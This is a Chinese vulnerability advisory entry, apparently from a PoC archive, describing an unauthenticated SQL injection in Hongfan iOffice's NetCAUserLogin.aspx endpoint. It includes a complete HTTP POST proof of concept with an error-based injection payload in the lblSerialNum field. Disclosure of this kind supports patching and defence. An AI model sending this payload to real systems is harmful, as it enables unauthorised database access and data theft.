---
title: 红帆 ioffice /iOffice/Identity/NetCAUserLogin.aspx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入,HW-2025,AI
vendor: 红帆
product: 红帆ioffice
published: '2025-07-29'
poc: Public
language: http
source: https://gobysec.net/updates#Hongfan
biupoc_url: https://poc.biu.life/ti/x5aYNYFynI_kYs_2zjbOvUC59os626CRcK9dx_rSZ8DbdCwbxDo6vYsqS2weQusGwZkQB_h_sqo4xx8cJj6a4oH6gIhYKAYq4qDtEIl0XpdGyuk7skRZGM0U2A
references:
- https://mrxn.net/jswz/ioffice-Identity-NetCAUserLogin-sqli.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/7
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/13
- https://www.ddpoc.com/DVB-2025-9800.html
- https://mrxn.net/jswz/page/13
---

# 红帆 ioffice /iOffice/Identity/NetCAUserLogin.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/x5aYNYFynI_kYs_2zjbOvUC59os626CRcK9dx_rSZ8DbdCwbxDo6vYsqS2weQusGwZkQB_h_sqo4xx8cJj6a4oH6gIhYKAYq4qDtEIl0XpdGyuk7skRZGM0U2A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入,HW-2025,AI
- **影响产品**：红帆ioffice
- **收录日期**：2025-07-29
- **PoC 状态**：Public

## 描述

红帆 ioffice 是一款企业级办公自动化系统，提供全面的文档管理、流程审批和协作功能。在 /iOffice/Identity/NetCAUserLogin.aspx 接口中存在 SQL 注入漏洞，攻击者可以通过构造恶意 SQL 语句，未授权访问数据库，获取敏感信息或对数据库进行破坏性操作。

## PoC

```http
POST /ioffice/Identity/NetCAUserLogin.aspx HTTP/1.1
X-MicrosoftAjax: Delta=true
Content-Type: application/x-www-form-urlencoded; charset=utf-8

ioScriptManager1%24ScriptManager1=updatePanel1%7CbtVerify&__EVENTTARGET=&__EVENTARGUMENT=&__VIEWSTATE=%2FwEPDwULLTEyMTUyMDIxNTRkZP07H79WIvd3R0It8GvgZeNLQtUV&__VIEWSTATEGENERATOR=65AD83CA&__SCROLLPOSITIONX=0&__SCROLLPOSITIONY=0&lblSerialNum=%27+AND+9176+IN+%28SELECT+%28CHAR%28113%29%2BCHAR%28112%29%2BCHAR%2898%29%2BCHAR%2898%29%2BCHAR%28113%29%2B%28SELECT+%28CASE+WHEN+%289176%3D9176%29+THEN+CHAR%2849%29+ELSE+CHAR%2848%29+END%29%29%2BCHAR%28113%29%2BCHAR%28112%29%2BCHAR%28107%29%2BCHAR%28118%29%2BCHAR%28113%29%29%29--+Vgmc&__ASYNCPOST=true&btVerify=
```

独立文件：[`pocs/2025/2025_红帆-ioffice-ioffice-identity-netcauserlogin-aspx-sql-注入漏洞.http`](../../pocs/2025/2025_红帆-ioffice-ioffice-identity-netcauserlogin-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Hongfan
- https://mrxn.net/jswz/ioffice-Identity-NetCAUserLogin-sqli.html
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/7
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/13
- https://www.ddpoc.com/DVB-2025-9800.html
- https://mrxn.net/jswz/page/13
